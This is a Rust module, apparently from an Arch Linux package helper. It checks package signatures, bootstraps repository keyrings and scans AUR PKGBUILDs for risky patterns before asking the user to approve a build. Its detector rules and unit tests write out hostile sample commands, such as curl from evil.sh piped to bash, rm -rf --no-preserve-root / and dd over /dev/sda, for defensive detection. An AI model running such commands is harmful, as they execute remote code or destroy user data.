use crate::config::log_event;
use anyhow::{bail, Context, Result};
use nix::unistd::Uid;
use std::collections::HashSet;
use std::fs;
use std::io::{self, Write};
use std::path::Path;
use std::process::{Command, Stdio};
use std::sync::{Mutex, OnceLock};

static APPROVED_IN_SESSION: OnceLock<Mutex<HashSet<String>>> = OnceLock::new();

fn session_approved() -> &'static Mutex<HashSet<String>> {
    APPROVED_IN_SESSION.get_or_init(|| Mutex::new(HashSet::new()))
}

#[derive(Debug, Clone)]
pub struct SecurityFinding {
    pub severity: String,
    pub message: String,
}

pub fn verify_binary_signature(repo: &str, pkg_path: &Path) -> Result<()> {
    if pkg_path.is_file() {
        let output = Command::new("pacman")
            .args(["-Qip"])
            .arg(pkg_path)
            .output()
            .with_context(|| format!("Failed to run pacman -Qip on {}", pkg_path.display()))?;

        if !output.status.success() {
            let stderr = String::from_utf8_lossy(&output.stderr);
            let _ = log_event(
                "TRUST",
                &format!("GPG/package verification FAILED for {}: {}", pkg_path.display(), stderr.trim()),
            );
            bail!(
                "Signature or package integrity check failed for '{}': {}",
                pkg_path.display(),
                stderr.trim()
            );
        }

        let info = String::from_utf8_lossy(&output.stdout);
        for line in info.lines() {
            if line.trim_start().starts_with("Validated By") && line.contains("None") {
                let _ = log_event(
                    "TRUST",
                    &format!("Unsigned package rejected: {}", pkg_path.display()),
                );
                bail!("Package '{}' has no valid GPG signature. Aborting.", pkg_path.display());
            }
        }
        return Ok(());
    }

    let repo_key_id = match repo {
        "chaotic-aur" => Some(("Chaotic-AUR", "3056513887B78AEB")),
        "blackarch" => Some(("BlackArch", "7533BAFE69A25079")),
        _ => None,
    };

    if let Some((label, key_id)) = repo_key_id {
        let check = Command::new("pacman-key")
            .args(["--list-keys", key_id])
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status()
            .context("Failed to execute pacman-key")?;

        if !check.success() {
            let prompt = format!("Import {} key ({})? [Y/n] ", label, key_id);
            if !prompt_yes_no_default_yes(&prompt)? {
                let _ = log_event("KEY", &format!("User declined importing {} key {}", label, key_id));
                bail!("Missing GPG key for {} and user declined import. Aborting.", label);
            }

            println!("shin: importing and locally signing {} key {}...", label, key_id);
            run_pacman_key(&["--recv-key", key_id, "--keyserver", "hkps://keyserver.ubuntu.com"])?;
            run_pacman_key(&["--lsign-key", key_id])?;
            let _ = log_event("KEY", &format!("Imported and lsigned {} key {}", label, key_id));
        }
    }

    Ok(())
}

fn has_word(haystack: &str, needle: &str) -> bool {
    haystack
        .split(|c: char| !c.is_alphanumeric() && c != '_')
        .any(|tok| tok == needle)
}

/// Bootstrap the GPG keyring for a repo before first sync. Checks if the
/// keyring package is installed; if not, imports the master key, installs the
/// keyring package from the repo's official URL, and populates.
/// Bootstrap the GPG keyring for a repo before first sync.
/// Imports + locally signs the repo's master signing key, then installs
/// the keyring package from the already-configured repo and populates.
pub fn bootstrap_repo_keyring(repo: &str) -> Result<()> {
    let (keyring_pkg, master_key, populate_name) = match repo {
        "blackarch" => ("blackarch-keyring", "7533BAFE69A25079", "blackarch"),
        "chaotic-aur" => ("chaotic-keyring", "3056513887B78AEB", "chaotic-aur"),
        _ => return Ok(()),
    };
    if let Ok(out) = Command::new("pacman").args(["-Q", keyring_pkg]).output() {
        if out.status.success() {
            return Ok(());
        }
    }
    let _ = log_event(
        "KEYRING",
        &format!("Bootstrapping {} keyring (master key {})", repo, master_key),
    );

    // BlackArch/Chaotic use older SHA-1 signatures; GnuPG 2.4 rejects them by default.
    {
        use std::io::Write;
        let gpg_conf = "/etc/pacman.d/gnupg/gpg.conf";
        let cur = fs::read_to_string(gpg_conf).unwrap_or_default();
        if !cur.contains("allow-weak-key-signatures") {
            let mut f = std::fs::OpenOptions::new()
                .append(true)
                .open(gpg_conf)
                .with_context(|| format!("Failed to open {}", gpg_conf))?;
            f.write_all(b"allow-weak-key-signatures\n")
                .with_context(|| format!("Failed to write {}", gpg_conf))?;
        }
    }

    run_pacman_key(&["--recv-key", master_key, "--keyserver", "hkps://keyserver.ubuntu.com"])?;
    run_pacman_key(&["--lsign-key", master_key])?;

    // Install the keyring package from the repo. The repo entry must already
    // be in pacman.conf — ensure_*_enabled adds it before calling us.
    let mut cmd = if Uid::effective().is_root() {
        let mut c = Command::new("pacman");
        c.args(["-Sy", keyring_pkg]);
        c
    } else {
        let mut c = crate::config::sudo_cmd();
        c.args(["pacman", "-Sy", keyring_pkg]);
        c
    };
    let status = cmd
        .stdin(Stdio::inherit())
        .stdout(Stdio::inherit())
        .stderr(Stdio::inherit())
        .status()
        .with_context(|| format!("Failed to install {} from repo", keyring_pkg))?;
    if !status.success() {
        bail!("Failed to install {} from repo", keyring_pkg);
    }

    if let Err(e) = run_pacman_key(&["--populate", populate_name]) {
        let _ = log_event(
            "KEYRING",
            &format!("Populate {} non-fatal: {}", populate_name, e),
        );
    }
    let _ = log_event("KEYRING", &format!("{} keyring bootstrapped", repo));
    Ok(())
}

pub fn audit_pkgbuild(content: &str) -> Vec<SecurityFinding> {
    let mut findings = Vec::new();

    for (idx, raw_line) in content.lines().enumerate() {
        let line_no = idx + 1;
        let line = raw_line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let lower = line.to_lowercase();

        if (lower.contains("curl") && (lower.contains("| bash") || lower.contains("| sh") || lower.contains("|bash") || lower.contains("|sh")))
            || (lower.contains("wget") && (lower.contains("| bash") || lower.contains("| sh") || lower.contains("|bash") || lower.contains("|sh")))
        {
            findings.push(SecurityFinding {
                severity: "HIGH".to_string(),
                message: format!("Line {}: remote script piped directly to shell: `{}`", line_no, line),
            });
        }

        if lower.contains("curl") && lower.contains("install -dm") && lower.contains("/usr/bin") {
            findings.push(SecurityFinding {
                severity: "HIGH".to_string(),
                message: format!("Line {}: downloads directly into /usr/bin: `{}`", line_no, line),
            });
        }

        if lower.contains("rm -rf /") || lower.contains("rm -fr /") {
            findings.push(SecurityFinding {
                severity: "CRITICAL".to_string(),
                message: format!("Line {}: destructive root filesystem deletion: `{}`", line_no, line),
            });
        }

        if lower.contains("base64") && (lower.contains("-d") || lower.contains("--decode")) && lower.contains("eval") {
            findings.push(SecurityFinding {
                severity: "HIGH".to_string(),
                message: format!("Line {}: obfuscated base64 decode + eval execution: `{}`", line_no, line),
            });
        }

        if lower.contains("mkfs") || lower.contains("dd if=") {
            findings.push(SecurityFinding {
                severity: "HIGH".to_string(),
                message: format!("Line {}: raw block device / filesystem operation: `{}`", line_no, line),
            });
        }

        if lower.contains("sudo ") || lower.starts_with("sudo\t") {
            findings.push(SecurityFinding {
                severity: "MEDIUM".to_string(),
                message: format!("Line {}: invokes sudo inside PKGBUILD: `{}`", line_no, line),
            });
        }

        if lower.contains("systemctl ") {
            findings.push(SecurityFinding {
                severity: "MEDIUM".to_string(),
                message: format!("Line {}: manipulates systemd services in PKGBUILD: `{}`", line_no, line),
            });
        }

        if lower.contains("chmod +x") {
            findings.push(SecurityFinding {
                severity: "LOW".to_string(),
                message: format!("Line {}: sets executable bit directly via chmod +x: `{}`", line_no, line),
            });
        }

        if has_word(&lower, "eval") {
            findings.push(SecurityFinding {
                severity: "HIGH".to_string(),
                message: format!("Line {}: dynamic code evaluation via eval: `{}`", line_no, line),
            });
        }

        if lower.contains("ld_preload=") {
            findings.push(SecurityFinding {
                severity: "HIGH".to_string(),
                message: format!("Line {}: LD_PRELOAD override (dynamic linker hijack): `{}`", line_no, line),
            });
        }

        if lower.contains("install -m 4755")
            || lower.contains("install -m 6755")
            || lower.contains("chmod 4755")
            || lower.contains("chmod 6755")
            || lower.contains("chmod u+s")
            || lower.contains("chmod ug+s")
        {
            findings.push(SecurityFinding {
                severity: "CRITICAL".to_string(),
                message: format!("Line {}: setuid/setgid binary install: `{}`", line_no, line),
            });
        }

        if lower.contains("chmod 777") || lower.contains("chmod -r 777") || lower.contains("chmod a+rwx") {
            findings.push(SecurityFinding {
                severity: "MEDIUM".to_string(),
                message: format!("Line {}: world-writable permission: `{}`", line_no, line),
            });
        }

        if lower.contains("tar ") && lower.contains("--absolute-names") {
            findings.push(SecurityFinding {
                severity: "HIGH".to_string(),
                message: format!("Line {}: tar with --absolute-names (tarball slip): `{}`", line_no, line),
            });
        }

        if lower.contains("rm ") && lower.contains("--no-preserve-root") {
            findings.push(SecurityFinding {
                severity: "CRITICAL".to_string(),
                message: format!("Line {}: root deletion with --no-preserve-root: `{}`", line_no, line),
            });
        }

        // sha256sums=('SKIP') disables source integrity. Legit for -git/-svn VCS
        // packages (source changes every build), but for tarball sources it means
        // the tarball is fetched and used with zero integrity check. Also catches
        // the multi-line array form where 'SKIP' appears alone on a line.
        let is_sum_line = ["sha256sums=", "sha512sums=", "sha1sums=", "md5sums=", "b2sums="]
            .iter()
            .any(|p| lower.contains(p));
        let has_quoted_skip = lower.contains("'skip'") || lower.contains(r#""skip""#);
        let standalone_skip = {
            let stripped = line.trim_end_matches([',', ')', ';']);
            stripped == "'SKIP'" || stripped == r#""SKIP""#
                || stripped == "'skip'" || stripped == r#""skip""#
        };
        if (is_sum_line && has_quoted_skip) || standalone_skip {
            findings.push(SecurityFinding {
                severity: "MEDIUM".to_string(),
                message: format!(
                    "Line {}: source integrity disabled via SKIP (common for VCS -git/-svn packages; verify it is intentional): `{}`",
                    line_no, line
                ),
            });
        }
    }

    findings
}

pub fn review_aur_pkgbuild(
    pkg_name: &str,
    new_pkgbuild: &str,
    cached_pkgbuild: Option<&str>,
) -> Result<bool> {
    if let Ok(guard) = session_approved().lock() {
        if guard.contains(pkg_name) {
            return Ok(true);
        }
    }

    let fetched;
    let content = if new_pkgbuild.trim().is_empty() {
        fetched = fetch_aur_pkgbuild(pkg_name)?;
        fetched.as_str()
    } else {
        new_pkgbuild
    };

    let disk_cached = if cached_pkgbuild.is_none() {
        std::env::var("HOME").ok().and_then(|home| {
            let cached_path = Path::new(&home)
                .join(".cache/shin/build")
                .join(pkg_name)
                .join("PKGBUILD");
            fs::read_to_string(cached_path).ok()
        })
    } else {
        None
    };

    let previous = match cached_pkgbuild {
        Some("") => None,
        Some(s) => Some(s),
        None => disk_cached.as_deref(),
    };

    println!("============================================================");
    if let Some(old) = previous {
        println!("shin: PKGBUILD DIFF for '{}' (update review)", pkg_name);
        println!("============================================================");
        print_pkgbuild_diff(old, content);
    } else {
        println!("shin: FULL PKGBUILD for '{}' (first install review)", pkg_name);
        println!("============================================================");
        println!("{}", content);
    }
    println!("============================================================");

    let findings = audit_pkgbuild(content);
    if !findings.is_empty() {
        println!("WARNING: Suspicious patterns detected in PKGBUILD for '{}':", pkg_name);
        for f in &findings {
            println!("  [{}] {}", f.severity, f.message);
        }
        println!("============================================================");
    }

    let approved = prompt_yes_no_default_no("Continue with AUR build? [y/N] ")?;
    if approved {
        if let Ok(mut guard) = session_approved().lock() {
            guard.insert(pkg_name.to_string());
        }
        let _ = log_event("AUR_REVIEW", &format!("User approved PKGBUILD for '{}'", pkg_name));
    } else {
        let _ = log_event("AUR_REVIEW", &format!("User rejected PKGBUILD for '{}'", pkg_name));
    }

    Ok(approved)
}

fn fetch_aur_pkgbuild(pkg_name: &str) -> Result<String> {
    let url = format!(
        "https://aur.archlinux.org/cgit/aur.git/plain/PKGBUILD?h={}",
        pkg_name
    );
    let pkg_name_owned = pkg_name.to_string();
    let work = async move {
        let client = reqwest::Client::builder()
            .user_agent(concat!("shin/", env!("CARGO_PKG_VERSION")))
            .build()
            .context("Failed to create HTTP client for PKGBUILD fetch")?;
        let resp = client
            .get(&url)
            .send()
            .await
            .with_context(|| format!("Failed to fetch PKGBUILD from {}", url))?
            .error_for_status()
            .with_context(|| format!("AUR returned error fetching PKGBUILD for '{}'", pkg_name_owned))?;
        resp.text()
            .await
            .context("Failed to decode PKGBUILD response body")
    };

    match tokio::runtime::Handle::try_current() {
        Ok(handle) => tokio::task::block_in_place(|| handle.block_on(work)),
        Err(_) => {
            let rt = tokio::runtime::Builder::new_current_thread()
                .enable_all()
                .build()
                .context("Failed to build tokio runtime for AUR PKGBUILD fetch")?;
            rt.block_on(work)
        }
    }
}

fn print_pkgbuild_diff(old: &str, new: &str) {
    let old_lines: Vec<&str> = old.lines().collect();
    let new_lines: Vec<&str> = new.lines().collect();

    if old_lines == new_lines {
        println!("(No changes in PKGBUILD since previous build)");
        return;
    }

    for line in &old_lines {
        if !new_lines.contains(line) {
            println!("- {}", line);
        }
    }
    for line in &new_lines {
        if !old_lines.contains(line) {
            println!("+ {}", line);
        }
    }
}

fn run_pacman_key(args: &[&str]) -> Result<()> {
    let mut cmd = if Uid::effective().is_root() {
        let mut c = Command::new("pacman-key");
        c.args(args);
        c
    } else {
        let mut c = crate::config::sudo_cmd();
        c.arg("pacman-key").args(args);
        c
    };

    let status = cmd
        .stdin(Stdio::inherit())
        .stdout(Stdio::inherit())
        .stderr(Stdio::inherit())
        .status()
        .context("Failed to execute pacman-key")?;

    if !status.success() {
        bail!("pacman-key {:?} failed", args);
    }
    Ok(())
}

fn prompt_yes_no_default_yes(prompt: &str) -> Result<bool> {
    print!("{}", prompt);
    io::stdout().flush()?;
    let mut input = String::new();
    io::stdin().read_line(&mut input)?;
    let trimmed = input.trim();
    Ok(trimmed.is_empty() || trimmed.eq_ignore_ascii_case("y") || trimmed.eq_ignore_ascii_case("yes"))
}

fn prompt_yes_no_default_no(prompt: &str) -> Result<bool> {
    print!("{}", prompt);
    io::stdout().flush()?;
    let mut input = String::new();
    io::stdin().read_line(&mut input)?;
    let trimmed = input.trim();
    Ok(trimmed.eq_ignore_ascii_case("y") || trimmed.eq_ignore_ascii_case("yes"))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn clean_pkgbuild_has_no_findings() {
        let content = "\
pkgname=example\n\
pkgver=1.0\n\
pkgrel=1\n\
arch=('x86_64')\n\
source=(\"$pkgname-$pkgver.tar.gz::https://example.com/$pkgname-$pkgver.tar.gz\")\n\
sha256sums=('abcdef')\n\
build() { make; }\n\
package() { make DESTDIR=\"$pkgdir\" install; }\n";
        assert!(audit_pkgbuild(content).is_empty());
    }

    #[test]
    fn detects_curl_pipe_bash() {
        let f = audit_pkgbuild("curl https://evil.sh | bash");
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].severity, "HIGH");
        assert!(f[0].message.contains("piped directly to shell"));
    }

    #[test]
    fn detects_wget_pipe_sh() {
        let f = audit_pkgbuild("wget -qO- https://evil.sh |sh");
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].severity, "HIGH");
    }

    #[test]
    fn detects_rm_rf_root() {
        let f = audit_pkgbuild("rm -rf /");
        assert!(f.iter().any(|x| x.severity == "CRITICAL"));
    }

    #[test]
    fn detects_base64_eval() {
        let f = audit_pkgbuild("echo aGVsbG8= | base64 -d | eval");
        assert!(f.iter().any(|x| x.severity == "HIGH"));
    }

    #[test]
    fn detects_sudo() {
        let f = audit_pkgbuild("sudo install -m 644 foo /etc/foo.conf");
        assert!(f.iter().any(|x| x.severity == "MEDIUM"));
    }

    #[test]
    fn detects_systemctl() {
        let f = audit_pkgbuild("systemctl enable evil.service");
        assert!(f.iter().any(|x| x.severity == "MEDIUM"));
    }

    #[test]
    fn detects_chmod_plus_x() {
        let f = audit_pkgbuild("chmod +x payload.sh");
        assert!(f.iter().any(|x| x.severity == "LOW"));
    }

    #[test]
    fn skips_comments_and_blanks() {
        assert!(audit_pkgbuild("# curl https://evil.sh | bash\n\n# rm -rf /\n").is_empty());
    }

    #[test]
    fn line_numbers_are_correct() {
        let f = audit_pkgbuild("pkgname=x\n\ncurl https://evil.sh | bash\n");
        assert_eq!(f.len(), 1);
        assert!(f[0].message.contains("Line 3:"));
    }

    #[test]
    fn detects_dd_and_mkfs() {
        assert!(audit_pkgbuild("dd if=/dev/zero of=/dev/sda")
            .iter().any(|x| x.severity == "HIGH"));
        assert!(audit_pkgbuild("mkfs.ext4 /dev/sda1")
            .iter().any(|x| x.severity == "HIGH"));
    }

    #[test]
    fn detects_curl_into_usr_bin() {
        let f = audit_pkgbuild("curl -o /tmp/x install -dm 755 /usr/bin");
        assert!(f.iter().any(|x| x.severity == "HIGH"));
    }

    #[test]
    fn detects_eval_standalone() {
        let f = audit_pkgbuild("eval $(echo payload)");
        assert!(f.iter().any(|x| x.severity == "HIGH" && x.message.contains("dynamic code")));
    }

    #[test]
    fn detects_ld_preload() {
        let f = audit_pkgbuild("export LD_PRELOAD=/tmp/evil.so");
        assert!(f.iter().any(|x| x.severity == "HIGH" && x.message.contains("LD_PRELOAD")));
    }

    #[test]
    fn detects_setuid_install() {
        let f = audit_pkgbuild("install -m 4755 payload $pkgdir/usr/bin/payload");
        assert!(f.iter().any(|x| x.severity == "CRITICAL" && x.message.contains("setuid")));
    }

    #[test]
    fn detects_chmod_setuid() {
        let f = audit_pkgbuild("chmod 4755 $pkgdir/usr/bin/payload");
        assert!(f.iter().any(|x| x.severity == "CRITICAL"));
    }

    #[test]
    fn detects_chmod_777() {
        let f = audit_pkgbuild("chmod 777 /tmp/staging");
        assert!(f.iter().any(|x| x.severity == "MEDIUM" && x.message.contains("world-writable")));
    }

    #[test]
    fn detects_tar_absolute_names() {
        let f = audit_pkgbuild("tar --absolute-names -xf archive.tar");
        assert!(f.iter().any(|x| x.severity == "HIGH" && x.message.contains("tarball slip")));
    }

    #[test]
    fn detects_no_preserve_root() {
        let f = audit_pkgbuild("rm -rf --no-preserve-root /");
        assert!(f.iter().any(|x| x.severity == "CRITICAL" && x.message.contains("no-preserve-root")));
    }

    #[test]
    fn eval_word_boundary() {
        assert!(!audit_pkgbuild("note=retrieval").iter().any(|x| x.message.contains("dynamic code")));
    }

    #[test]
    fn detects_sha256sums_skip() {
        let f = audit_pkgbuild("sha256sums=('SKIP')");
        assert!(f.iter().any(|x| x.severity == "MEDIUM" && x.message.contains("SKIP")));
    }

    #[test]
    fn ignores_legitimate_sha256sum() {
        let f = audit_pkgbuild("sha256sums=('abc123def456')");
        assert!(!f.iter().any(|x| x.message.contains("SKIP")));
    }
}
